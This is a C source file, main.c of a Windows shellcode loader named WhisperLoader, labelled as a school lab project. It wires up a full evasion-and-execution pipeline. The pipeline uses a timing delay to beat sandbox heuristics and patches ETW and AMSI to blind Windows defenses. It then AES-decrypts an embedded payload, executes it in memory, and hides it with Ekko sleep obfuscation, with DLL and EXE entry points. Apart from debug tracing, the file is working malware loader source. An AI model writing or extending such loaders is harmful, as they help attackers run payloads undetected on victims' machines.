/*
 * main.c - WhisperLoader pipeline orchestration and entry points.
 * Generated project; authorized school lab use ONLY.
 *
 * Pipeline: optional delay -> anti-analysis gate -> ETW/AMSI patches ->
 * decrypt payload (AES-256-CBC, SHA-256 chained key/IV) -> technique
 * execution (wf_exec) -> optional Ekko sleep obfuscation.
 */
#include <windows.h>
#include "runtime.h"
#include "config.h"
#include "hashes.h"
#include "strings.h"
#include "payload.h"
#include "syscalls.h"
#include "aes.h"
#include "sha256.h"
#include "evasions.h"

static volatile LONG g_done = 0;
#if DEBUG_OUT
static int wf_auto = 0;   /* WF_AUTO=1: headless mode, no blocking boxes */
#endif

#if !IS_EXE
static volatile LONG g_loaded = 0;
#endif

/* ---- the payload pipeline ---- */
#if DEBUG_OUT
/* ---- single-log instrumentation: every stage appends to wf_g_log, one
   MessageBox at the end; a UEF dumps the log on any crash ---- */
char wf_g_log[2048];
unsigned wf_g_log_len = 0;
int (WINAPI* wf_mb)(void*, const char*, const char*, unsigned) = NULL;

static void wf_file_trace(const char* s) {
    /* trace lives under the current user's profile; %PUBLIC% is the fallback
       (no CRT: GetEnvironmentVariableA + lstrcatA only) */
    static char paths[4][MAX_PATH];
    static int paths_init = 0;
    static int reported = 0;
    char m[80];
    DWORD wr = 0, gle;
    int len = lstrlenA(s);
    unsigned p;
    HANDLE h = INVALID_HANDLE_VALUE;
    if (!paths_init) {
        const char* suffixes[3] = { "\\wf_trace.txt", "\\wf_trace1.txt", "\\wf_trace2.txt" };
        char prof[MAX_PATH];
        unsigned i, j;
        paths_init = 1;
        DWORD n = GetEnvironmentVariableA("USERPROFILE", prof, sizeof(prof));
        if (n == 0 || n >= sizeof(prof)) lstrcpyA(prof, "C:\\Users\\Public");
        for (i = 0; i < 3; i++) {
            for (j = 0; prof[j] != 0 && j < MAX_PATH - 16; j++) paths[i][j] = prof[j];
            paths[i][j] = 0;
            lstrcatA(paths[i], suffixes[i]);
        }
        lstrcpyA(paths[3], "C:\\Users\\Public\\wf_trace.txt");
    }
    for (p = 0; p < 4 && h == INVALID_HANDLE_VALUE; p++) {
        h = CreateFileA(paths[p], GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                        OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    }
    if (h == INVALID_HANDLE_VALUE) {
        gle = GetLastError();
        if (!reported++) { wsprintfA(m, "trace open failed gle=%lu", gle); MessageBoxA(NULL, m, "wf-trace", 0); }
        return;
    }
    SetFilePointer(h, 0, NULL, FILE_END);
    if (!WriteFile(h, s, len, &wr, NULL) || wr != (DWORD)len) {
        gle = GetLastError();
        if (!reported++) { wsprintfA(m, "trace write failed wr=%lu gle=%lu len=%d", wr, gle, len); MessageBoxA(NULL, m, "wf-trace", 0); }
    }
    CloseHandle(h);
}

void wf_log_append(const char* s) {
    const char* p = s;
    while (*p && wf_g_log_len < sizeof(wf_g_log) - 1) wf_g_log[wf_g_log_len++] = *p++;
    wf_g_log[wf_g_log_len] = 0;
    wf_file_trace(s); /* the ORIGINAL string, not the advanced pointer */
}
static void wf_log_hex(const BYTE* p, unsigned n) {
    char tmp[3]; unsigned i;
    for (i = 0; i < n; i++) {
        unsigned b = p[i];
        tmp[0] = b < 0xA0 ? '0' + b / 16 : 'A' + b / 16 - 10;
        tmp[1] = (b & 15) < 10 ? '0' + (b & 15) : 'A' + (b & 15) - 10;
        tmp[2] = 0;
        wf_log_append(tmp);
    }
}
static void wf_log_u32(const char* pre, unsigned long v) {
    char tmp[12]; unsigned i = 0;
    wf_log_append(pre);
    do { tmp[i++] = "0123456789"[v % 10]; v /= 10; } while (v);
    while (i) wf_g_log[wf_g_log_len++] = tmp[--i];
    wf_g_log[wf_g_log_len] = 0;
}
static LONG CALLBACK wf_uef(EXCEPTION_POINTERS* ei);
static LONG CALLBACK wf_veh(EXCEPTION_POINTERS* ei);
static void wf_debug_init(void) {
    {
        typedef void* (WINAPI* fn_aveh_t)(ULONG, void*);
        HMODULE k = GetModuleHandleA("kernel32.dll");
#if !DEBUG_QUIET
        fn_aveh_t av = (fn_aveh_t)(void*)GetProcAddress(k, "AddVectoredExceptionHandler");
        if (av != NULL) av(1, (void*)wf_veh);
#endif
    }

    typedef void* (WINAPI* fn_lla_t)(const char*);
    typedef void* (WINAPI* fn_suef_t)(void*);
    HMODULE k32;
    wf_log_append("init0;");
    wf_log_append("lla=");
    wf_log_hex((const BYTE*)&wf_g_log, 2); /* marker: file write works */
    wf_log_append("k32resolve;");
    k32 = GetModuleHandleA("kernel32.dll");
    wf_log_append("k32ok;");
    {
#if !DEBUG_QUIET
        fn_suef_t suef = (fn_suef_t)(void*)GetProcAddress(k32, "SetUnhandledExceptionFilter");
        if (suef != NULL) suef((void*)wf_uef);
        wf_log_append("uef;");
#endif
    }
    wf_log_append("enter;");
    if (wf_mb != NULL) wf_mb(NULL, "trace armed", "wf-trace", 0);
}
static void wf_apphex(unsigned long long v) {
    char b[17]; int i;
    for (i = 0; i < 16; i++) { b[i] = "0123456789ABCDEF"[(v >> 60) & 15]; v <<= 4; }
    b[16] = 0;
    wf_log_append(b);
}
static LONG CALLBACK wf_veh(EXCEPTION_POINTERS* ei) {
    static int hits = 0;
    char m[16];
    if (hits++ < 3) {
        wf_log_append("VEH code=");
        wf_apphex((unsigned long long)ei->ExceptionRecord->ExceptionCode);
        wf_log_append(" rip=");
        wf_apphex((unsigned long long)ei->ContextRecord->Rip);
        wf_log_append(" rw=");
        wf_apphex((unsigned long long)ei->ExceptionRecord->ExceptionInformation[0]);
        wf_log_append(" addr=");
        wf_apphex((unsigned long long)ei->ExceptionRecord->ExceptionInformation[1]);
        wf_log_append(" rcx=");
        wf_apphex((unsigned long long)ei->ContextRecord->Rcx);
        wf_log_append(" rsp=");
        wf_apphex((unsigned long long)ei->ContextRecord->Rsp);
        wsprintfA(m, " hit=%d;", hits);
        wf_log_append(m);
        wf_log_append("\r\n");
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
static LONG CALLBACK wf_uef(EXCEPTION_POINTERS* ei) {
    char tmp[32]; unsigned i = 0;
    unsigned long code = (unsigned long)ei->ExceptionRecord->ExceptionCode;
    unsigned long long rip = (unsigned long long)ei->ContextRecord->Rip;
    wf_log_append("EXC code=");
    do { tmp[i++] = "0123456789ABCDEF"[code & 15]; code >>= 4; } while (code);
    while (i) wf_g_log[wf_g_log_len++] = tmp[--i];
    wf_log_append(" rip=");
    i = 0;
    do { tmp[i++] = "0123456789ABCDEF"[(rip >> 60) & 15]; rip <<= 4; } while (++i < 16);
    wf_g_log[wf_g_log_len] = 0;
    wf_log_append(wf_g_log + wf_g_log_len - 16);
    wf_log_append(";\r\n");
    wf_g_log[wf_g_log_len] = 0;
    if (wf_mb != NULL) wf_mb(NULL, wf_g_log, "wf-trace", 0);
    return EXCEPTION_EXECUTE_HANDLER;
}
#define WF_STEP(n) do { wf_log_append(n); wf_log_append(";"); } while (0)
#else
#define WF_STEP(n) do { } while (0)
#endif

static void wf_pipeline(void) {
    BYTE key[32];
    BYTE iv[16];
    BYTE dig[32];
    char kbuf[96];
    unsigned ks = 0;
    unsigned i;
    void* rw = NULL;
    void* rxBase = NULL;
    DWORD rxLen = 0;
    typedef void* (WINAPI* fn_va_t)(void*, DWORD, DWORD, DWORD);
    fn_va_t va;

    wf_syscalls_init();

#if DELAY_SECS > 0
    /* settle before the noisy part: defeats run-once timing heuristics that
       expect alloc->write->execute within ms of module load */
    wf_delay_ms((DWORD)DELAY_SECS * 1000UL);
#endif

#if ETW_PATCH
    wf_patch_etw();
#endif
    WF_STEP("2: syscalls+patches done");
#if AMSI_PATCH
    wf_patch_amsi();
#endif

    /* key/iv: explicit build key if provided, else SHA256(WF_SALT + buildid)
       and iv = SHA256(key)[:16] */
#if WF_BUILDKEY_DEFINED
    for (i = 0; i < 32; i++) { key[i] = WF_BUILDKEY[i]; }
#else
    while (WF_SALT[ks] != 0) { kbuf[ks] = WF_SALT[ks]; ks++; }
    for (i = 0; i < sizeof(g_buildid) - 1; i++) { kbuf[ks + i] = g_buildid[i]; }
    ks += (unsigned)(sizeof(g_buildid) - 1);
    sha256((const BYTE*)kbuf, (size_t)ks, key);
#endif
    sha256(key, 32, dig);
    for (i = 0; i < 16; i++) { iv[i] = dig[i]; }

    /* decrypt into a scratch RW buffer */
    va = (fn_va_t)wf_kfunc(HASH_VIRTUALALLOC);
    if (va == NULL) return;
    rw = va(NULL, (DWORD)(WF_PAYLOAD_LEN + 16),
            0x3000 /* MEM_COMMIT|MEM_RESERVE */, 0x04 /* PAGE_READWRITE */);
    if (rw == NULL) return;
    wf_copy(rw, g_payload, (unsigned long)WF_PAYLOAD_LEN);
    aes_cbc_decrypt(key, iv, (BYTE*)rw, (DWORD)WF_PAYLOAD_LEN);
#if DEBUG_OUT
    wf_log_append("key="); wf_log_hex(key, 8);
    wf_log_append(" iv="); wf_log_hex(iv, 8);
    wf_log_append(" p0="); wf_log_hex((const BYTE*)rw, 8);
    wf_log_append(";");
#endif
    WF_STEP("3: decrypted");

    if (wf_exec((const BYTE*)rw, (DWORD)WF_PAYLOAD_LEN, &rxBase, &rxLen)) {
        wf_dbg(S(S_dbg3));          /* "wf: exec ok" */
        WF_STEP("4: exec ok");
#if SLEEP_OBF_SECS > 0 && ARCH_X64
        /* ekko never returns: log the real last stage so the trace does not
           end mid-pipeline and read as a failure */
        WF_STEP("sleep-obf: entering");
        wf_ekko_sleep(rxBase, rxLen);
#endif
    } else {
        WF_STEP("wf_exec FAILED");
    }
    WF_STEP("5: pipeline end");
#if DEBUG_OUT
    if (!wf_auto && !DEBUG_QUIET && wf_mb != NULL) wf_mb(NULL, wf_g_log, "wf-trace", 0);
#endif
}

static void wf_run_once(void) {
#if DEBUG_OUT
    /* WF_AUTO=1 (headless/automated runs): skip the blocking attach and
       result MessageBoxes; the file trace carries the same evidence */
    {
        char autoBuf[4];
        DWORD n = GetEnvironmentVariableA("WF_AUTO", autoBuf, sizeof(autoBuf));
        wf_auto = (n != 0 && n < sizeof(autoBuf));
    }
    if (!wf_auto && !DEBUG_QUIET) {
    /* attach window: shows a box and waits, so the debugger can attach */
    MessageBoxA(NULL,
        "Attach your debugger now (File->Attach->rundll32.exe),\n"
        "set Options->Preferences->Events->Exit Process,\n"
        "press Run (F9), then click OK here to continue.",
        "wf-attach", 0);
    wf_debug_init();
    }
#endif
    if (g_done != 0) return;
    if (InterlockedCompareExchange(&g_done, 1, 0) != 0) return;
    wf_pipeline();
}

#if !IS_EXE

BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, void* reserved) {
    (void)hinst;
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        g_loaded = 1;               /* flag only; no payload work here */
    }
    return TRUE;
}

{{EXPORT_FUNCS}}

#else /* IS_EXE */

int main(void) {
    wf_run_once();
    return 0;
}

#endif /* IS_EXE */
